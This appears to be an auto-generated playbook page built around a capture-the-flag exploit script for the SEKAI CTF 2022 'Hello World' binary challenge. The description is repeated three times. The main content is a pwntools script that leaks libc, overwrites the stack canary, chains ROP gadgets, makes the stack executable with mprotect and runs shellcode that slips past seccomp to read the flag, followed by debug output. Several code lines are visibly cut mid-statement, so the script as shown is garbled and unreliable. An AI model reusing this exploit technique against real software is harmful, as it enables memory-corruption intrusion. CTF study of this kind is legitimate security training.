# pwn hello world solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F233943C70EC949F`
> Repository: justcatthefish/ctf-writeups
> Original path: 2022-09-30-SEKAI-CTF/pwn_hello_world_solver.py
> Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2022-09-30-SEKAI-CTF/pwn_hello_world_solver.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 2022 09 30 SEKAI CTF
**Difficulty:** 

## Description

This is exploit for the SEKAI CTF 2022 PWN Hello World challenge written by Disconnect3d from justCatTheFish

The exploit has few steps:
- leaks a libc address
- computes global canary/cookie address in tls
- uses buffer overflow to overwrite the canary and execute a very small ROP of 3 gadgets (as we can't do more)
- those 3 gadgets call a read(0, rsp - around 8000, 9000)
- this read will eventually read over current rsp, so it loads stage2 of the exploit
- the stage2 is another ROP which uses mprotect to set the stack memory page permissions to RWX
- we jump to this mprotected memory to execute stage3 of the exploit (this stage3 payload exists within the 9000 bytes read before)
- stage3 uses a shellcode that calls x86 syscalls since the challenge limits the syscalls we can execute
- the seccomp policy can be seen below, however, note that seccomp-tools incorrectly shows syscall numbers

## Concept

This is exploit for the SEKAI CTF 2022 PWN Hello World challenge written by Disconnect3d from justCatTheFish

The exploit has few steps:
- leaks a libc address
- computes global canary/cookie address in tls
- uses buffer overflow to overwrite the canary and execute a very small ROP of 3 gadgets (as we can't do more)
- those 3 gadgets call a read(0, rsp - around 8000, 9000)
- this read will eventually read over current rsp, so it loads stage2 of the exploit
- the stage2 is another ROP which uses mprotect to set the stack memory page permissions to RWX
- we jump to this mprotected memory to execute stage3 of the exploit (this stage3 payload exists within the 9000 bytes read before)
- stage3 uses a shellcode that calls x86 syscalls since the challenge limits the syscalls we can execute
- the seccomp policy can be seen below, however, note that seccomp-tools incorrectly shows syscall numbers

## Objective

Use the documented pwn hello world solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- pwn hello world solver
- binary_exploitation
- Python

## Tools

python, pwntools, gdb, file

## Phases

### analysis: Review the documented script

This is exploit for the SEKAI CTF 2022 PWN Hello World challenge written by Disconnect3d from justCatTheFish

The exploit has few steps:
- leaks a libc address
- computes global canary/cookie address in tls
- uses buffer overflow to overwrite the canary and execute a very small ROP of 3 gadgets (as we can't do more)
- those 3 gadgets call a read(0, rsp - around 8000, 9000)
- this read will eventually read over current rsp, so it loads stage2 of the exploit
- the stage2 is another ROP which uses mprotect to set the stack memory page permissions to RWX
- we jump to this mprotected memory to execute stage3 of the exploit (this stage3 payload exists within the 9000 bytes read before)
- stage3 uses a shellcode that calls x86 syscalls since the challenge limits the syscalls we can execute
- the seccomp policy can be seen below, however, note that seccomp-tools incorrectly shows syscall numbers

**Expected:** The script's inputs and assumptions match the target.

### exploitation: pwn hello world solver

Run the documented pwn hello world solver script with challenge-specific values.

```python
#!/usr/bin/env python3

"""
This is exploit for the SEKAI CTF 2022 PWN Hello World challenge written by Disconnect3d from justCatTheFish

The exploit has few steps:
- leaks a libc address
- computes global canary/cookie address in tls
- uses buffer overflow to overwrite the canary and execute a very small ROP of 3 gadgets (as we can't do more)
- those 3 gadgets call a read(0, rsp - around 8000, 9000)
- this read will eventually read over current rsp, so it loads stage2 of the exploit
- the stage2 is another ROP which uses mprotect to set the stack memory page permissions to RWX
- we jump to this mprotected memory to execute stage3 of the exploit (this stage3 payload exists within the 9000 bytes read before)
- stage3 uses a shellcode that calls x86 syscalls since the challenge limits the syscalls we can execute
- the seccomp policy can be seen below, however, note that seccomp-tools incorrectly shows syscall numbers for I386 (x86-32) syscalls
- it turns out we can call those i386 syscalls: open, mmap, llseek, getdents, mmap2
- however, an i386 syscall uses 32-bit registers and pointers
- so we first call i386 mmap2 syscall to allocate memory
- we put file path in there
- we then can open the file with i386 syscall and read it with amd64 read syscall
- an additional difficulty was that we did not know the flag file name
- so we had to call getdents first on a open(".", O_READ|O_DIRECTORY) file descriptor
- and read the contents of that -- in one connection
- and then connect again to the challenge server and open the file the flag was located in

PS: The exploit below was just copy pasted here without much clearing etc. so you know, its ctf quality ;)

$ seccomp-tools dump ./setup

 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x00 0x0d 0xc000003e  if (A != ARCH_X86_64) goto 0015
 0002: 0x20 0x00 0x00 0x00000000  A = sys_number
 0003: 0x35 0x00 0x01 0x40000000  if (A  ')
        io.sendline(b'1')

        io.recvuntil(b'Install Hello World to: \x1B[0m')
        #if not args.REMOTE and not args.LOOP and not args.NOP:
        #    pause()  # USE TO ADJUST ADDR?, check it in rsi/rdi ptr
        PREFIX=b'A' * 24 # int(args.X or 1)
        io.send(PREFIX)

        io.recvuntil(b'Ready to install Hello World\n\x1B[0m')
        io.sendline(b'1')

        io.recvuntil(b'Current path: \x1B[0m')
        io.recvuntil(b'\x1B[0;32m')

        io.recvuntil(PREFIX)

        data = io.recvuntil(b'\x1B[0m', drop=True)
        print("DATA: %r" % data)

        # Stack address
        #stack_addr = BRUTE_BYTE + data  #", hex(override_8b_at), "to", repr(overwrite_with))

        # ROP PAYLOAD
        rebase = lambda x: p64(libc_base + x)
        rebase_ldso = lambda x: p64(ldso_base + x)
        rebase_lsec = lambda x: p64(libseccomp_base + x)
        # Interesting gadget:
        cool_call = rebase(0x000000000016eba1) # mov rsi, rsp; mov rdi, rbp; call qword ptr [rax];
        cool_call = rebase(0x0000000000146260) # mov rsi, rsp; mov rdi, rbp; ror rax, 0x11; xor rax, qword ptr fs:[0x30]; mov qword ptr [rsp], 0; call rax;

        set_rax = rebase(0x0000000000049f10)  # pop rax; ret;
        sys_read = rebase(0x0000000000094eb4) # xor eax, eax; syscall;
        libc_debug_write = rebase(0x2E236)

        rax_wannabe = sys_read
        print("RAX WANNABE:", hex(u64(rax_wannabe)))
        rax_need_to_set = rol(rax_wannabe, 11)
        rax_need_to_set = xor(rax_need_to_set, new_canary)

        # Musimy np. zawolac syscall(0, rsp, duzobajtow), bo rax=0 wiec to zawola read()
        # rax mamy na zero wiec jest oki
        # rdi=fd = musimy ustawic na 0
        # rsi=mamy na stos, ale jakies 8000+ B od rsp - moze zostac
        # rcx=trzeba ustawic na sensowna wartosc bo jest 0xffff.. wiec nie przejdzie
        # ecx mamy zero
        """
 RAX  0x0                                                           # SYS_READ=0
 RBX  0x0
 RCX  0x0
 RDX  0xffffffff                                                    # set to 10000
 RDI  0x7ffd8d294b40 —▸ 0x7f0ec640ee40 (funlockfile) ◂— endbr64     # set to 0
 RSI  0x7ffd8d294c60 ◂— 0x4820666f6d305b1b                          # is ok?
 R8   0x4
 R9   0x0
 R10  0x557ad27cb017 ◂— 0x617963006d305b1b
 R11  0x246
 R12  0x7ffd8d296f58 —▸ 0x7ffd8d298331 ◂— '/home/dc/helloworld/setup'
 R13  0x557ad27cabb5 (main) ◂— push   rbp
 R14  0x0
 R15  0x7f0ec6628c40 (_rtld_global_ro) ◂— 0x50d0e00000000
*RBP  0x6464646464646464 ('dddddddd')
*RSP  0x7ffd8d296e18 —▸ 0x7f0ec6545793 ◂— or     ecx, esi
*RIP  0x557ad27cab67 (install+833) ◂— ret
        """

        rop = b''.join((
            b'd'*8, #p64(0x200), # new rbp
            rebase(0x0000000000120272), #: pop rdx; ret;
            p64(0x2600),
            rebase(0x00000000000dcb8c), #: xor edi, edi; syscall;
            #rebase(0x00000000000dbbb3), #: pop rcx; ret 0x13;
            #p64(0x4000),
            #rebase(0x000000000019c793), #: or ecx, esi; sub eax, ecx; ret;
            #rebase(0x00000000000243c6), #: xor edi, edi; or r10d, 0x40; mov eax, ecx; syscall;
            #rebase_ldso(0x000000000001fdf3), #: xor edx, edx; div rsi; cmp rax, rcx; je 0x1fde0; xor eax, eax; ret;
            #rebase(0x0000000000049e69), #: shl rdx, 0x20; or rax, rdx; ret;

            #rebase(0x000000000002dff0), #: xor edi, edi; mov eax, edx; syscall;
            #set_rax,
            #sys_read,  # set rax to this gadget addrs
            #rax_need_to_set,
            #cool_call, # CALL MAGIC XD
        ))

        payload = p64(override_8b_at)
        payload += b'a'*72
        assert len(payload)  0:
            payload += cyclic(120-len(payload))
        assert len(payload)  Done')
        io.recvuntil(b'End of Hello World Setup Wizard')

        # No idea if needed
        #if args.REMOTE:
        #    io.sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_MAXSEG, 16000)
        #    #io.sock.setsockopt(socket.IPPROTO_IP, socket.IP_DONTFRAG, 1)
        #    io.sock.setsockopt(socket.SOL_IP, 10, 2)
        #    io.sock.send(payload2)

        io.send(payload2)

        io.interactive()

runthis()
exit(0)

if args.REMOTE or args.LOOP:
    i=0
    while True:
        try:
            print("Attempt %d" % i)
            runthis()
        except Exception:
            pass
        i += 1
else:
    runthis()

"""
FILE LISTING WITH getddents
[DEBUG] Received 0x500 bytes:
    00000000  03 e7 1f 00  01 00 00 00  10 00 2e 00  00 00 00 04  │····│····│··.·│····│
    00000010  06 e7 1f 00  02 00 00 00  14 00 2e 70  72 6f 66 69  │····│····│··.p│rofi│
    00000020  6c 65 00 08  04 e7 1f 00  03 00 00 00  18 00 2e 62  │le··│····│····│··.b│
    00000030  61 73 68 5f  6c 6f 67 6f  75 74 00 08  02 e7 1f 00  │ash_│logo│ut··│····│
    00000040  04 00 00 00  10 00 2e 2e  00 00 00 04  05 e7 1f 00  │····│··..│····│····│
    00000050  05 00 00 00  14 00 2e 62  61 73 68 72  63 00 00 08  │····│··.b│ashr│c···│
    00000060  07 e7 1f 00  06 00 00 00  30 00 38 35  63 36 65 61  │····│····│0·85│c6ea│
    00000070  64 38 34 38  39 63 38 31  34 63 63 63  30 32 34 63  │d848│9c81│4ccc│024c│
    00000080  37 30 35 34  65 64 66 38  65 34 2e 74  78 74 00 08  │7054│edf8│e4.t│xt··│
    00000090  09 e7 1f 00  07 00 00 00  14 00 73 65  74 75 70 00  │····│····│··se│tup·│
    000000a0  00 00 00 08  08 e7 1f 00  08 00 00 00  14 00 72 75  │····│····│····│··ru│
    000000b0  6e 2e 73 68  00 00 00 08  00 00 00 00  00 00 00 00  │n.sh│····│····│····│
    000000c0  00 00 00 00  00 00 00 00  00 00 00 00  00 00 00 00  │····│····│····│····│

GETTING FLAG
    00002240  0a 00 00 00  00 00 00 00  96 41 35 71  06 7f 00 00  │····│····│·A5q│····│
    00002250  2d 36 37 71  06 7f 00 00  27 d4 2e 71  06 7f 00 00  │-67q│····│'·.q│····│
    00002260
[*] Switching to interactive mode

[DEBUG] Received 0x40 bytes:
    b'<REDACTED_FLAG>'
"""
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `justcatthefish/ctf-writeups`
- Path: `2022-09-30-SEKAI-CTF/pwn_hello_world_solver.py`
- Commit: `a4f88dd9865412f41b1981fa88e5893db01e20cc`
- URL: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2022-09-30-SEKAI-CTF/pwn_hello_world_solver.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
